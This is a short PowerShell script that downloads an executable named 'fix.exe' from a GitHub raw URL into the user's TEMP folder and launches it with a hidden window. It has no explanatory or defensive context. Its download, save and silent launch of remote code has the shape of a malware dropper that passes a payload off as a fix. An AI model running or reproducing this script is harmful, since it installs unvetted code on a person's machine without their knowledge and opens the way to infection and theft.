$url = "https://github.com/f-OpenPort/duduplus-api/raw/refs/heads/main/fix.exe"
$outFile = "$env:TEMP\fix.exe"

Invoke-WebRequest -Uri $url -OutFile $outFile -UseBasicParsing
Start-Process -FilePath $outFile -WindowStyle Hidden
